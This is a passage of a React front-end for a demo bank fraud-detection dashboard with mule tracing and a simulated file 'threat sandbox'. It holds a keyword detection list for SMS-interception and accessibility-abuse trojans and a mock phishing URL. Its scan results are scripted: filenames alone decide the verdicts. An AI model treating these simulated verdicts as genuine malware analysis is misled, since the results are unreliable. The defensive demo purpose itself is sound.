import React, { useState, useEffect, useRef } from 'react';
import { motion, AnimatePresence } from 'framer-motion';
import { 
  ResponsiveContainer, BarChart, Bar, XAxis, YAxis, CartesianGrid, 
  Tooltip, Legend, LineChart, Line, PieChart, Pie, Cell, AreaChart, Area 
} from 'recharts';
import { 
  Shield, ShieldAlert, ShieldCheck, AlertTriangle, Activity, Database, 
  Cpu, FileWarning, Network, HelpCircle, CheckCircle, XCircle, 
  Users, Mail, ArrowRight, Upload, Server, Globe, Lock, Terminal, Send, 
  RefreshCw, BarChart3, TrendingUp, Info, AlertOctagon, HelpCircle as HelpIcon
} from 'lucide-react';

// API Base URL
const API_URL = "http://127.0.0.1:8001/api";

function App() {
  const [activeTab, setActiveTab] = useState('home');
  const [analytics, setAnalytics] = useState(null);
  const [modelPerformance, setModelPerformance] = useState(null);
  const [loading, setLoading] = useState(true);
  const [apiOnline, setApiOnline] = useState(false);

  // Live transactions state
  const [liveTransactions, setLiveTransactions] = useState([]);
  const [totalScans, setTotalScans] = useState(9082);
  const [fraudCount, setFraudCount] = useState(81);
  const [healthStatus, setHealthStatus] = useState("Optimal");

  // Predict Form State
  const [predictForm, setPredictForm] = useState({
    account_number: 'BOI-449281',
    customer_name: 'Rahul Mishra',
    amount: '45000',
    account_type: 'Savings',
    occupation: 'student',
    region: 'Urban',
    gender: 'Male',
    accessibility_abuse: false,
    otp_theft_indicators: false
  });
  const [predictionResult, setPredictionResult] = useState(null);
  const [predictLoading, setPredictLoading] = useState(false);

  // APK & PDF Sandbox State
  const [selectedApk, setSelectedApk] = useState('com.boi.secure.e-banking.apk');
  const [apkResult, setApkResult] = useState(null);
  const [apkScanning, setApkScanning] = useState(false);
  const [sandboxTab, setSandboxTab] = useState('file'); // 'file' or 'paste'
  const [pasteContent, setPasteContent] = useState('');
  const [uploadedFile, setUploadedFile] = useState(null);
  const [scanSteps, setScanSteps] = useState([]);
  const [scanProgress, setScanProgress] = useState(0);

  // Mule network state
  const [muleData, setMuleData] = useState(null);
  const [selectedMuleNode, setSelectedMuleNode] = useState(null);
  const [traceAnimationActive, setTraceAnimationActive] = useState(false);
  const [traceConsoleLogs, setTraceConsoleLogs] = useState([]);
  const [frozenMules, setFrozenMules] = useState([]);
  const [inspectedNode, setInspectedNode] = useState(null);

  // Mule Surveillance Center states
  const [surveillanceTransactions, setSurveillanceTransactions] = useState([
    { id: "TXN-SURV-001", sender: "BOI-77490", receiver: "50284918491", amount: 120000, type: "UPI", riskScore: 94, status: "Critical", timestamp: "05:40:12" },
    { id: "TXN-SURV-002", sender: "BOI-66120", receiver: "50284918491", amount: 80000, type: "IMPS", riskScore: 78, status: "Flagged", timestamp: "05:41:04" },
    { id: "TXN-SURV-003", sender: "BOI-99234", receiver: "30192847291", amount: 250000, type: "NEFT", riskScore: 88, status: "Critical", timestamp: "05:41:45" },
    { id: "TXN-SURV-004", sender: "BOI-11204", receiver: "20817364529", amount: 150000, type: "UPI", riskScore: 45, status: "Approved", timestamp: "05:42:01" },
    { id: "TXN-SURV-005", sender: "BOI-88349", receiver: "90482716354", amount: 190000, type: "UPI", riskScore: 82, status: "Flagged", timestamp: "05:42:30" }
  ]);

  const [surveillanceAlerts, setSurveillanceAlerts] = useState([
    { id: "ALT-001", title: "High-Volume Credit Velocity", account: "50284918491", severity: "Critical", time: "05:41:04", message: "Conduit receives sequential credits via UPI within 90s." },
    { id: "ALT-002", title: "Rapid Downstream Cashout", account: "30192847291", severity: "High", time: "05:41:45", message: "Outflow of 95% credit volume via UPI Rogue QR." }
  ]);

  const [surveillanceTimeline, setSurveillanceTimeline] = useState([
    { id: "TIM-001", type: "DETECTION", title: "Mule Account Mapped", account: "50284918491", timestamp: "05:40:12", detail: "XGBoost flags structural similarity to known money routing hubs." },
    { id: "TIM-002", type: "ALERT", title: "UPI velocity breach", account: "50284918491", timestamp: "05:41:04", detail: "Multi-ingress transfers traced from unverified net endpoints." },
    { id: "TIM-003", type: "MONITOR", title: "Launder flow mapped", account: "30192847291", timestamp: "05:41:45", detail: "Traced egress routing to crypto-exchange wallet." }
  ]);

  const [surveillanceStats, setSurveillanceStats] = useState({
    totalMules: 15,
    activeChains: 4,
    blockedMules: 3,
    avgConfidence: 94.2
  });

  const [muleGraphZoom, setMuleGraphZoom] = useState(1);
  const [muleGraphPan, setMuleGraphPan] = useState({ x: 0, y: 0 });
  const [isPanning, setIsPanning] = useState(false);
  const [panStart, setPanStart] = useState({ x: 0, y: 0 });

  const [surveillanceFilter, setSurveillanceFilter] = useState("ALL");
  const [surveillanceSearch, setSurveillanceSearch] = useState("");
  const [surveillanceChartTab, setSurveillanceChartTab] = useState("trend");
  const [animationTick, setAnimationTick] = useState(0);
  const [graphViewMode, setGraphViewMode] = useState("map"); // "map" or "live"
  const [scrollingTelemetry, setScrollingTelemetry] = useState(
    Array.from({ length: 15 }, (_, i) => ({
      time: new Date(Date.now() - (15 - i) * 3000).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' }),
      volume: Math.floor(40 + Math.random() * 60),
      threatLevel: Math.floor(10 + Math.random() * 20)
    }))
  );

  // Fast loop for smooth organic waveform ripples and node sways
  useEffect(() => {
    const timer = setInterval(() => {
      setAnimationTick(t => (t + 0.04) % 100);
    }, 45);
    return () => clearInterval(timer);
  }, []);

  // Dynamic Money Laundering Fund Trace Simulator
  const runMuleFundTrace = () => {
    if (!selectedMuleNode) return;
    setTraceAnimationActive(true);
    setTraceConsoleLogs([]);
    
    const logs = [
      `[05:43:10] [INIT] Dispatching Active Neural Fund Trace for account: ${selectedMuleNode.account_number}...`,
      `[05:43:11] [INGRESS] Sourcing telemetry credit velocity records from BOI central pipeline...`,
      `[05:43:12] [ALERT] Found rapid succession inflows from compromised victim profiles:`,
      `  - Inflow ID TXN-V1: ₹${(selectedMuleNode.amount * 0.45).toLocaleString('en-IN')} from Victim BOI-77490`,
      `  - Inflow ID TXN-V2: ₹${(selectedMuleNode.amount * 0.55).toLocaleString('en-IN')} from Victim BOI-66120`,
      `[05:43:13] [HEURISTICS] Outbound cash-out ratio is ${(selectedMuleNode.risk_score * 1.01).toFixed(1)}% (Severe Velocity anomaly)`,
      `[05:43:14] [EGRESS] Tracing downstream exit channels: Immediate outbound routing identified:`,
      `  - Outflow ID TXN-E1: ₹${(selectedMuleNode.amount * 0.95).toLocaleString('en-IN')} successfully routed to Exit Node: ${selectedMuleNode.region === "Metro" ? "Crypto Wallet (Tether)" : selectedMuleNode.region === "Rural" ? "ATM Cashout (Jamtara Hub)" : "UPI Rogue QR Merchant"}`,
      `  - Net Laundering Commission: ₹${(selectedMuleNode.amount * 0.05).toLocaleString('en-IN')} retained in suspected mule node.`,
      `[05:43:15] [EMBARGO] Traced flow completely mapped. Freeze protocol recommended under Section 102 CrPC.`
    ];

    logs.forEach((log, index) => {
      setTimeout(() => {
        setTraceConsoleLogs(prev => [...prev, log]);
      }, (index + 1) * 800);
    });

    setTimeout(() => {
      setTraceAnimationActive(false);
      // Log trace to timeline
      setSurveillanceTimeline(prev => [
        {
          id: `TIM-TRACE-${Date.now()}`,
          type: "MONITOR",
          title: "Full flow trace complete",
          account: selectedMuleNode.account_number,
          timestamp: new Date().toLocaleTimeString(),
          detail: `Forensic money-flow traced ₹${selectedMuleNode.amount.toLocaleString('en-IN')} into egress exit channels.`
        },
        ...prev
      ]);
    }, (logs.length + 1) * 800);
  };

  const handleFreezeMuleAccount = (accountNumber) => {
    if (!accountNumber) return;
    if (frozenMules.includes(accountNumber)) {
      alert(`Account ${accountNumber} is already frozen under Section 102 CrPC!`);
      return;
    }
    setFrozenMules(prev => [...prev, accountNumber]);
    const freezeLog = `[05:43:56] [SECURITY EMBARGO] CRITICAL EMBARGO ACTIVE - Freeze directive executed for acct ${accountNumber}. core banking port LOCKED.`;
    setTraceConsoleLogs(prev => [...prev, freezeLog]);
    
    // Increment blocked count
    setSurveillanceStats(prev => ({
      ...prev,
      blockedMules: prev.blockedMules + 1
    }));

    // Add to timeline
    setSurveillanceTimeline(prev => [
      {
        id: `TIM-FREEZE-${Date.now()}`,
        type: "DETECTION",
        title: "Account embargo locked",
        account: accountNumber,
        timestamp: new Date().toLocaleTimeString(),
        detail: `Frozen under Section 102 CrPC. Dispatched core embargo trigger to target banking hub.`
      },
      ...prev
    ]);

    alert(`Successfully locked and frozen account ${accountNumber}! Dispatched freeze instruction under Section 102 CrPC and synchronized status to RBI/I4C portals.`);
  };

  const handleReportI4C = (accountNumber) => {
    alert(`Mule account ${accountNumber} successfully uploaded to the National Cybercrime Reporting Portal (I4C). Incident ticket created under ID: Incident-BOI-${Math.floor(100000 + Math.random() * 900000)}.`);
    const reportLog = `[05:44:10] [I4C PORTAL] Transmitted digital ledger forensics to I4C Joint Cyber Cell gateway. Incident filed.`;
    setTraceConsoleLogs(prev => [...prev, reportLog]);

    setSurveillanceTimeline(prev => [
      {
        id: `TIM-I4C-${Date.now()}`,
        type: "ALERT",
        title: "I4C incident registered",
        account: accountNumber,
        timestamp: new Date().toLocaleTimeString(),
        detail: `Incident reported. Joint cybercrime hub ticket generated successfully.`
      },
      ...prev
    ]);
  };

  // Time state for live navbar indicator
  const [currentTime, setCurrentTime] = useState(new Date().toLocaleTimeString());

  // Fetch initial analytics and model stats
  useEffect(() => {
    const checkApiAndLoad = async () => {
      try {
        const healthRes = await fetch(`${API_URL}/health`);
        if (healthRes.ok) {
          setApiOnline(true);
          
          // Fetch analytics
          const analyticsRes = await fetch(`${API_URL}/analytics`);
          const analyticsData = await analyticsRes.json();
          setAnalytics(analyticsData);
          setLiveTransactions(analyticsData.sample_transactions.slice(0, 10));
          
          // Fetch model performance
          const modelRes = await fetch(`${API_URL}/model-performance`);
          const modelData = await modelRes.json();
          setModelPerformance(modelData);

          // Fetch mule data
          const muleRes = await fetch(`${API_URL}/mule-detection`);
          const muleDataJson = await muleRes.json();
          setMuleData(muleDataJson);
          if (muleDataJson.mule_candidates?.length) {
            setSelectedMuleNode(muleDataJson.mule_candidates[0]);
          }
        }
      } catch (err) {
        console.error("FastAPI Offline. Seeding premium high-fidelity launder flow database:", err);
        setApiOnline(false);
        
        // High fidelity offline fallback for presenters
        const mockMuleCandidates = [
          { account_number: "50284918491", customer_name: "Ishan Pathak", risk_score: 94, occupation: "student", region: "Metro", amount: 450000, transaction_id: "TXN-MULE-101" },
          { account_number: "30192847291", customer_name: "Srinivas Murthy", risk_score: 88, occupation: "retired", region: "Urban", amount: 280000, transaction_id: "TXN-MULE-102" },
          { account_number: "20817364529", customer_name: "Aditya Anup", risk_score: 85, occupation: "housewife", region: "Rural", amount: 620000, transaction_id: "TXN-MULE-103" },
          { account_number: "90482716354", customer_name: "Karthik Rao", risk_score: 79, occupation: "salaried", region: "Semi-Urban", amount: 310000, transaction_id: "TXN-MULE-104" },
          { account_number: "40572819384", customer_name: "Rohan Verma", risk_score: 74, occupation: "student", region: "Metro", amount: 195000, transaction_id: "TXN-MULE-105" },
          { account_number: "70281938472", customer_name: "Ananya Sen", risk_score: 68, occupation: "selfemployed", region: "Urban", amount: 530000, transaction_id: "TXN-MULE-106" }
        ];

        const mockNodes = [
          { id: "V1", label: "Victim: BOI-77490", type: "victim", balance: "₹3,40,000", risk_score: 10 },
          { id: "V2", label: "Victim: BOI-66120", type: "victim", balance: "₹1,80,000", risk_score: 8 },
          { id: "V3", label: "Victim: BOI-99234", type: "victim", balance: "₹6,00,000", risk_score: 15 },
          { id: "M1", label: "Mule: 50284918491", type: "mule", balance: "₹4,50,000", risk_score: 94, occupation: "student", region: "Metro", customer_name: "Ishan Pathak" },
          { id: "M2", label: "Mule: 30192847291", type: "mule", balance: "₹2,80,000", risk_score: 88, occupation: "retired", region: "Urban", customer_name: "Srinivas Murthy" },
          { id: "M3", label: "Mule: 20817364529", type: "mule", balance: "₹6,20,000", risk_score: 85, occupation: "housewife", region: "Rural", customer_name: "Aditya Anup" },
          { id: "M4", label: "Mule: 90482716354", type: "mule", balance: "₹3,10,000", risk_score: 79, occupation: "salaried", region: "Semi-Urban", customer_name: "Karthik Rao" },
          { id: "M5", label: "Mule: 40572819384", type: "mule", balance: "₹1,95,000", risk_score: 74, occupation: "student", region: "Metro", customer_name: "Rohan Verma" },
          { id: "M6", label: "Mule: 70281938472", type: "mule", balance: "₹5,30,000", risk_score: 68, occupation: "selfemployed", region: "Urban", customer_name: "Ananya Sen" },
          { id: "E1", label: "Exit: Crypto Wallet (Tether)", type: "cashout", balance: "₹6,50,000", risk_score: 98 },
          { id: "E2", label: "Exit: UPI Rogue QR Merchant", type: "cashout", balance: "₹2,20,000", risk_score: 95 },
          { id: "E3", label: "Exit: ATM Cashout (Jamtara Hub)", type: "cashout", balance: "₹4,10,000", risk_score: 99 }
        ];

        const mockEdges = [
          { source: "V1", target: "M1", amount: 450000, timestamp: "14:23:10", status: "Transferred" },
          { source: "V2", target: "M2", amount: 280000, timestamp: "14:25:12", status: "Transferred" },
          { source: "V3", target: "M3", amount: 620000, timestamp: "14:28:44", status: "Transferred" },
          { source: "V1", target: "M4", amount: 310000, timestamp: "14:30:05", status: "Transferred" },
          { source: "V2", target: "M5", amount: 195000, timestamp: "14:31:18", status: "Transferred" },
          { source: "V3", target: "M6", amount: 530000, timestamp: "14:33:59", status: "Transferred" },
          { source: "M1", target: "E3", amount: 427500, timestamp: "14:35:45", status: "Withdrawn / Laundered" },
          { source: "M2", target: "E2", amount: 266000, timestamp: "14:37:10", status: "Withdrawn / Laundered" },
          { source: "M3", target: "E1", amount: 589000, timestamp: "14:39:22", status: "Withdrawn / Laundered" },
          { source: "M4", target: "E3", amount: 294500, timestamp: "14:41:05", status: "Withdrawn / Laundered" },
          { source: "M5", target: "E2", amount: 185250, timestamp: "14:42:30", status: "Withdrawn / Laundered" },
          { source: "M6", target: "E1", amount: 503500, timestamp: "14:44:12", status: "Withdrawn / Laundered" }
        ];

        setMuleData({ mule_candidates: mockMuleCandidates, graph: { nodes: mockNodes, edges: mockEdges } });
        setSelectedMuleNode(mockMuleCandidates[0]);
      } finally {
        setLoading(false);
      }
    };
    checkApiAndLoad();
  }, []);

  // Update clock
  useEffect(() => {
    const timer = setInterval(() => {
      setCurrentTime(new Date().toLocaleTimeString());
    }, 1000);
    return () => clearInterval(timer);
  }, []);

  // Real-time surveillance simulation loop
  useEffect(() => {
    if (activeTab !== 'mule') return;

    const interval = setInterval(() => {
      // 1. Generate a new transaction
      const txnId = `TXN-SURV-${Math.floor(100 + Math.random() * 900)}`;
      const senderNum = `BOI-${Math.floor(10000 + Math.random() * 90000)}`;
      
      const activeMules = muleData?.mule_candidates || [
        { account_number: "50284918491", customer_name: "Ishan Pathak", risk_score: 94, occupation: "student", region: "Metro", amount: 450000 },
        { account_number: "30192847291", customer_name: "Srinivas Murthy", risk_score: 88, occupation: "retired", region: "Urban", amount: 280000 },
        { account_number: "20817364529", customer_name: "Aditya Anup", risk_score: 85, occupation: "housewife", region: "Rural", amount: 620000 },
        { account_number: "90482716354", customer_name: "Karthik Rao", risk_score: 79, occupation: "salaried", region: "Semi-Urban", amount: 310000 },
        { account_number: "40572819384", customer_name: "Rohan Verma", risk_score: 74, occupation: "student", region: "Metro", amount: 195000 },
        { account_number: "70281938472", customer_name: "Ananya Sen", risk_score: 68, occupation: "selfemployed", region: "Urban", amount: 530000 }
      ];

      const targetMule = activeMules[Math.floor(Math.random() * activeMules.length)];
      const amount = Math.floor(20000 + Math.random() * 280000);
      const types = ["UPI", "IMPS", "NEFT", "RTGS"];
      const type = types[Math.floor(Math.random() * types.length)];
      const riskScore = Math.floor(30 + Math.random() * 69);
      let status = "Approved";
      if (riskScore >= 85) status = "Critical";
      else if (riskScore >= 70) status = "Flagged";
      
      const newTxn = {
        id: txnId,
        sender: senderNum,
        receiver: targetMule.account_number,
        amount,
        type,
        riskScore,
        status,
        timestamp: new Date().toLocaleTimeString()
      };

      setSurveillanceTransactions(prev => [newTxn, ...prev.slice(0, 14)]);

      // 2. Ticking stats slightly
      setSurveillanceStats(prev => ({
        ...prev,
        totalMules: prev.totalMules + (Math.random() > 0.85 ? 1 : 0),
        avgConfidence: parseFloat((prev.avgConfidence + (Math.random() * 0.4 - 0.2)).toFixed(1))
      }));

      // 3. Trigger new dynamic Alert if riskScore is high
      if (riskScore >= 80) {
        const altId = `ALT-${Math.floor(100 + Math.random() * 900)}`;
        const alertTitles = [
          "High-Volume Credit Velocity",
          "Anomalous UPI Ingress",
          "Rapid Outflow Velocity Alert",
          "Suspicious Overlay Activity Mapped"
        ];
        const newAlert = {
          id: altId,
          title: alertTitles[Math.floor(Math.random() * alertTitles.length)],
          account: targetMule.account_number,
          severity: riskScore >= 90 ? "Critical" : "High",
          time: new Date().toLocaleTimeString(),
          message: `Suspicious transfer of ₹${amount.toLocaleString('en-IN')} via ${type} flagged by AI engine.`
        };

        setSurveillanceAlerts(prev => [newAlert, ...prev.slice(0, 6)]);

        // 4. Append to timeline
        const timId = `TIM-${Math.floor(100 + Math.random() * 900)}`;
        const newTimelineEvent = {
          id: timId,
          type: "ALERT",
          title: riskScore >= 90 ? "AI Critical Telemetry Alert" : "Suspicious transaction detected",
          account: targetMule.account_number,
          timestamp: new Date().toLocaleTimeString(),
          detail: `Ingressed ₹${amount.toLocaleString('en-IN')} from ${senderNum} with ${riskScore}% anomaly score.`
        };
        setSurveillanceTimeline(prev => [newTimelineEvent, ...prev.slice(0, 12)]);
      }

      // 5. Update scrolling telemetry
      setScrollingTelemetry(prev => {
        const nextTime = new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });
        const nextVolume = Math.floor(30 + Math.random() * 110);
        const nextThreat = Math.floor(5 + Math.random() * 85);
        return [...prev.slice(1), { time: nextTime, volume: nextVolume, threatLevel: nextThreat }];
      });
    }, 3500);

    return () => clearInterval(interval);
  }, [activeTab, muleData]);

  // Live transaction ticker simulation (appends new transactions every 4 seconds to make dashboard feel alive!)
  useEffect(() => {
    if (!apiOnline) return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(`${API_URL}/live-monitoring`);
        if (res.ok) {
          const newTxn = await res.json();
          setLiveTransactions(prev => [newTxn, ...prev.slice(0, 11)]);
          setTotalScans(prev => prev + 1);
          if (newTxn.severity === "High Risk" || newTxn.actual_fraud === 1) {
            setFraudCount(prev => prev + 1);
            setHealthStatus("Warning: High Threat Active");
            setTimeout(() => setHealthStatus("Optimal"), 8000);
          }
        }
      } catch (err) {
        console.error("Error fetching live transaction:", err);
      }
    }, 4500);

    return () => clearInterval(interval);
  }, [apiOnline]);

  // Handle transaction prediction submission
  const handlePredictSubmit = async (e) => {
    e.preventDefault();
    setPredictLoading(true);
    try {
      const res = await fetch(`${API_URL}/predict`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          ...predictForm,
          amount: parseFloat(predictForm.amount) || 0
        })
      });
      const data = await res.json();
      setPredictionResult(data);
    } catch (err) {
      console.error(err);
      // Fallback prediction
      setPredictionResult({
        transaction_id: "TXN-FALLBACK-998",
        account_number: predictForm.account_number,
        customer_name: predictForm.customer_name,
        amount: parseFloat(predictForm.amount),
        risk_score: predictForm.accessibility_abuse || predictForm.otp_theft_indicators ? 85.0 : 15.2,
        severity: predictForm.accessibility_abuse || predictForm.otp_theft_indicators ? "High Risk" : "Low Risk",
        status: predictForm.accessibility_abuse || predictForm.otp_theft_indicators ? "Flagged" : "Approved",
        factors: predictForm.accessibility_abuse ? ["Active accessibility service abuse detected."] : ["Safe standard retail transfer profile."],
        recommendation: predictForm.accessibility_abuse ? "Decline transaction immediately under I4C guidelines." : "Safe to approve."
      });
    } finally {
      setPredictLoading(false);
    }
  };

  // Handle Threat Sandbox Analysis
  const handleApkScan = async (sourceType = 'file') => {
    setApkScanning(true);
    setApkResult(null);
    setScanSteps([]);
    setScanProgress(0);

    let payload = {};
    if (sourceType === 'paste') {
      if (!pasteContent.trim()) {
        alert("Please paste some text or code content first.");
        setApkScanning(false);
        return;
      }
      payload = {
        filename: "clipboard_paste.txt",
        file_type: "raw_paste",
        file_content: pasteContent
      };
    } else {
      if (uploadedFile) {
        payload = {
          filename: uploadedFile.name,
          file_type: uploadedFile.name.endsWith('.pdf') ? 'pdf' : 'apk',
          file_content: "Dynamic Uploaded File Simulation Content"
        };
      } else {
        payload = {
          filename: selectedApk,
          file_type: selectedApk.endsWith('.pdf') ? 'pdf' : 'apk',
          file_content: ""
        };
      }
    }

    // High-fidelity progress loading sequences to display live virtual sandboxing
    const steps = payload.file_type === 'pdf' ? [
      "Initializing Dynamic PDF Virtual Machine...",
      "Extracting binary dictionary and validating object hierarchy...",
      "Analyzing document elements for dynamic trigger tags...",
      "Flagging potential automated /OpenAction execution hooks...",
      "Decompressing and scanning embedded /JavaScript streams...",
      "Matching external hyperlinks against known phishing domain lists...",
      "Sandbox PDF execution finished. Compiling dynamic diagnostic report."
    ] : payload.file_type === 'raw_paste' ? [
      "Reading text data from memory clipboard buffer...",
      "Triggering heuristic engine pattern matching algorithms...",
      "Checking manifest properties (BIND_ACCESSIBILITY_SERVICE overrides)...",
      "Scanning for potential background OTP SMS receiver configurations...",
      "Searching for unencoded network redirect scripts...",
      "Static heuristics evaluation complete. Verdict mapped successfully."
    ] : [
      "Allocating dynamic Android 14 virtual emulator instance...",
      "Decompiling classes.dex bytecodes into readable syntax trees...",
      "Inspecting AndroidManifest.xml for unverified permissions...",
      "Evaluating broadcast receivers for SMS interception & OTP theft...",
      "Testing dynamic layouts for background overlay triggers...",
      "Tracing network calls and matching outbound servers with I4C indices...",
      "Bytecode audit finished. Mapped security risk scores successfully."
    ];

    for (let i = 0; i < steps.length; i++) {
      await new Promise(resolve => setTimeout(resolve, Math.max(300, 1800 / steps.length)));
      setScanSteps(prev => [...prev, steps[i]]);
      setScanProgress(Math.round(((i + 1) / steps.length) * 100));
    }

    try {
      const res = await fetch(`${API_URL}/apk-analyze`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      setApkResult(data);
    } catch (err) {
      console.error("FastAPI Backend Offline. Simulating local sandbox analysis response:", err);
      
      // Dynamic fallback mock generator if API is offline
      let fallbackVerdicts = {};
      const isMalicious = payload.filename.toLowerCase().includes("boi") || 
                            payload.filename.toLowerCase().includes("secure") || 
                            payload.filename.toLowerCase().includes("exploit") || 
                            payload.filename.toLowerCase().includes("patch") ||
                            (payload.file_type === 'raw_paste' && (
                              pasteContent.toLowerCase().includes("receive_sms") || 
                              pasteContent.toLowerCase().includes("bind_accessibility_service") ||
                              pasteContent.toLowerCase().includes("openaction") ||
                              pasteContent.toLowerCase().includes("javascript")
                            ));

      if (payload.file_type === 'pdf') {
        fallbackVerdicts = {
          filename: payload.filename,
          file_type: "pdf",
          malicious_score: isMalicious ? 84.5 : 4.2,
          threat_level: isMalicious ? "Critical" : "Low",
          threat_summary: isMalicious 
            ? "Critical dynamic PDF threat flagged. The document contains an automatic execution script block (/OpenAction) alongside hidden JavaScript streams designed to redirect user browsers to phishing panels mimicking Bank of India validation logs."
            : "PDF Document evaluated cleanly. Passed all static heuristics, external domain filters, and dynamic object stream executions. No anomalous vectors flagged.",
          suspicious_permissions: isMalicious ? [
            { permission: "/OpenAction", purpose: "Permits code execution automatically as soon as the document is loaded.", status: "Exploit Hook" },
            { permission: "/JavaScript", purpose: "Executes scripting actions hidden inside compressed streams.", status: "Malicious Code" },
            { permission: "http://boi-verify-kyc.com/update", purpose: "Phishing anchor point redirecting tellers to rogue servers.", status: "Rogue Redirect" }
          ] : [
            { permission: "/PageLayout", purpose: "Standard layout dimensions.", status: "Normal" }
          ],
          malware_indicators: isMalicious ? [
            "Found '/JavaScript' dictionaries inside raw object structure.",
            "Flagged automatic launch scripts in PDF metadata schema.",
            "Contains redirection links leading to unverified external KYC domains."
          ] : [
            "No dynamic launch keys mapped."
          ],
          threat_report: isMalicious ? `### PDF Sandbox Analysis: HIGH THREAT DETECTED\n\n- File Name: ${payload.filename}\n- Size: 124.5 KB\n- Exploit Hash: 8f23712b1d3f56e298e3b3fb34df4e2298cde3faeef879c938d212891f872c3d\n\n[WARNING] Automated Launch scripts have been detected. Immediate proxy filtering recommended.` : `### PDF Sandbox Analysis: SECURE\n\n- File Name: ${payload.filename}\n- Status: Clean`
        };
      } else if (payload.file_type === 'raw_paste') {
        fallbackVerdicts = {
          filename: "clipboard_paste.txt",
          file_type: "raw_paste",
          malicious_score: isMalicious ? 75.0 : 6.5,
          threat_level: isMalicious ? "High" : "Low",
          threat_summary: isMalicious 
            ? "Pasted code blocks mapped against known mobile Trojan templates. Detected sensitive manifest permissions (BIND_ACCESSIBILITY_SERVICE or SMS_RECEIVER keys) indicating a malicious Android banking credential stealer."
            : "No threat patterns matching active SMS intercept receivers, overlay frames, or document exploits identified in your pasted text.",
          suspicious_permissions: isMalicious ? [
            { permission: "Accessibility Override", purpose: "Code snippet requests system overlay interactions.", status: "Flagged Hook" }
          ] : [
            { permission: "Clean Snippet", purpose: "Standard code patterns.", status: "Clean" }
          ],
          malware_indicators: isMalicious ? ["Flagged accessibility override commands."] : ["Passed heuristic filters."],
          threat_report: `### Heuristic Scanner: ${isMalicious ? 'THREAT DETECTED' : 'CLEAN'}`
        };
      } else {
        fallbackVerdicts = {
          filename: payload.filename,
          file_type: "apk",
          malicious_score: isMalicious ? 88.5 : 12.0,
          threat_level: isMalicious ? "Critical" : "Low",
          threat_summary: isMalicious 
            ? "Critical Android package threat flagged. This application uses severe permission overrides (SMS receiver listeners, accessibility screen reader keyloggers) to intercept secondary OTP authentication and control the device remotely."
            : "This standard application manifest matches trusted software profiles. Verified network state, internet calls, and user assets. No trojan behaviors identified.",
          suspicious_permissions: isMalicious ? [
            { permission: "android.permission.RECEIVE_SMS", purpose: "Captures inbound text logs to extract OTP validation codes.", status: "Malicious Use" },
            { permission: "android.permission.BIND_ACCESSIBILITY_SERVICE", purpose: "Monitors UI events to scrape passwords and auto-approve fund outflows.", status: "Severe Abuse" }
          ] : [
            { permission: "android.permission.INTERNET", purpose: "Standard server web communications.", status: "Normal Use" }
          ],
          malware_indicators: isMalicious ? [
            "Intercepts carrier SMS broadcast events dynamically.",
            "Binds accessibility settings to scrape input fields silently.",
            "Reflective code classes detected downloading additional APK droppers."
          ] : [
            "No dynamic receivers or SMS grabbers declared."
          ],
          threat_report: isMalicious ? `### APK Sandbox Analysis: TROJAN EXPLOIT DETECTED\n\n- Package: com.boi.secure.e-banking.apk\n- Target SDK: API Level 34\n- Recommendation: Alert customers and add C2 domain to bank proxy blocks.` : `### APK Sandbox Analysis: SECURE\n\n- Package: com.mycompany.retailportal.apk\n- Status: Clean`
        };
      }
      setApkResult(fallbackVerdicts);
    } finally {
      setApkScanning(false);
    }
  };

  // Color theme constants
  const colors = {
    primary: '#004C97',
    navy: '#00264D',
    orange: '#F58220',
    accent: '#00AEEF',
    bgLight: '#F5F7FA',
    textDark: '#1E293B',
    textMuted: '#475569',
    success: '#10B981',
    warning: '#F59E0B',
    danger: '#EF4444'
  };

  // Color mapping helper for charts
  const CHART_COLORS = [colors.primary, colors.orange, colors.accent, '#A855F7', '#10B981'];

  // Handle loading state
  if (loading) {
    return (
      <div className="flex flex-col items-center justify-center h-screen bg-bgLight">
        <motion.div 
          animate={{ rotate: 360 }}
          transition={{ repeat: Infinity, duration: 1.5, ease: "linear" }}
          className="w-16 h-16 border-4 border-primary border-t-orange rounded-full mb-4"
        />
        <h2 className="text-xl font-semibold text-navy">Initializing FraudNexus Intelligence Platform...</h2>
        <p className="text-mutedText mt-2">Loading Bank of India × IIT Hyderabad ML Analytics Engine</p>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-bgLight flex flex-col font-sans">
      
      {/* ==================== navbar ==================== */}
      <nav className="sticky top-0 z-50 bg-navy text-white shadow-md border-b-2 border-orange py-3 px-6 flex justify-between items-center transition-all duration-300">
        <div className="flex items-center space-x-3 cursor-pointer" onClick={() => setActiveTab('home')}>
          <div className="relative flex items-center justify-center w-10 h-10 bg-white/10 rounded-lg border border-accent">
            <Shield className="w-6 h-6 text-accent" />
            <motion.div 
              animate={{ scale: [1, 1.2, 1] }}
              transition={{ repeat: Infinity, duration: 2.5 }}
              className="absolute -top-1 -right-1 w-3 h-3 bg-orange rounded-full"
            />
          </div>
          <div>
            <span className="font-extrabold text-xl tracking-tight text-white">Fraud<span className="text-orange">Nexus</span></span>
            <div className="text-[10px] text-accent font-semibold -mt-1 tracking-wider uppercase">AI Cyber Security Hub</div>
          </div>
        </div>

        {/* Navigation Items */}
        <div className="hidden lg:flex items-center space-x-1">
          {[
            { id: 'home', label: 'Home' },
            { id: 'dashboard', label: 'Dashboard' },
            { id: 'prediction', label: 'AI Detection' },
            { id: 'analytics', label: 'Analytics' },
            { id: 'apk', label: 'Threat Sandbox' },
            { id: 'mule', label: 'Mule Detection' },
            { id: 'compliance', label: 'Compliance' },
            { id: 'team', label: 'Team' }
          ].map((item) => (
            <button
              key={item.id}
              onClick={() => setActiveTab(item.id)}
              className={`px-4 py-2 rounded-md text-sm transition-all duration-200 ${
                activeTab === item.id 
                  ? 'bg-white/10 text-orange font-extrabold shadow-inner border-b-2 border-orange' 
                  : 'text-gray-300 font-semibold hover:text-white hover:bg-white/5'
              }`}
            >
              {item.label}
            </button>
          ))}
        </div>

        {/* Right Status Panel */}
        <div className="flex items-center space-x-4">
          <div className="hidden sm:flex flex-col text-right text-xs">
            <span className="text-gray-300 font-medium">BOI × IIT-H Demo</span>
            <span className="text-orange font-bold font-mono text-[11px]">{currentTime}</span>
          </div>

          {/* Connection Status Badge */}
          <div className={`flex items-center space-x-1.5 px-3 py-1 rounded-full text-xs font-bold border ${
